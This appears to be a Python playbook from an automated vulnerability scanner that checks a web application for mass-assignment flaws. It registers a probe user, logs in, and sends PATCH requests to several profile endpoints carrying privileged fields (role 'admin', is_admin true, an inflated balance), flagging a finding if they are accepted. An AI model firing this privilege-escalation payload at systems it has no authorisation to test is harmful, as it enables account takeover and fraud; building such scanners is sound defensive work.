import json as _json

from app.modules.agent.findings import Finding
from app.modules.agent.playbooks import register
from app.modules.agent.playbooks.base import BasePlaybook
from app.modules.agent.probe import HTTPProbe


@register
class MassAssignmentPlaybook(BasePlaybook):
    vuln_type = "MASS_ASSIGNMENT"
    description = "Test if PATCH/PUT user endpoints accept privileged fields like role or is_admin"

    async def run(self, target_url: str, probe: HTTPProbe, context: dict) -> Finding | None:
        password = "Pr0be#Pass!"
        email = "mass-assign-probe@cyberforge.io"

        await probe.post(f"{target_url}/api/v1/auth/register", json={"email": email, "password": password})
        r_login = await probe.post(f"{target_url}/api/v1/auth/login", json={"email": email, "password": password})
        if r_login.status_code != 200:
            return None

        token = _json.loads(r_login.response_body).get("access_token", "")
        headers = {"Authorization": f"Bearer {token}"}

        privileged_payload = {"role": "admin", "is_admin": True, "balance": 999999}
        update_paths = ["/api/v1/users/me", "/api/v1/auth/me", "/api/v1/profile"]
        for path in update_paths:
            r_patch = await probe.patch(f"{target_url}{path}", json=privileged_payload, headers=headers)
            if r_patch.status_code == 200:
                body = _json.loads(r_patch.response_body)
                if body.get("role") == "admin" or body.get("is_admin") is True or body.get("balance") == 999999:
                    return Finding(
                        vuln_type="MASS_ASSIGNMENT",
                        confidence=0.95,
                        evidence=f"PATCH {path} accepted and reflected privileged fields: {list(privileged_payload.keys())}",
                        request_log=r_patch.to_log(),
                    )
        return None
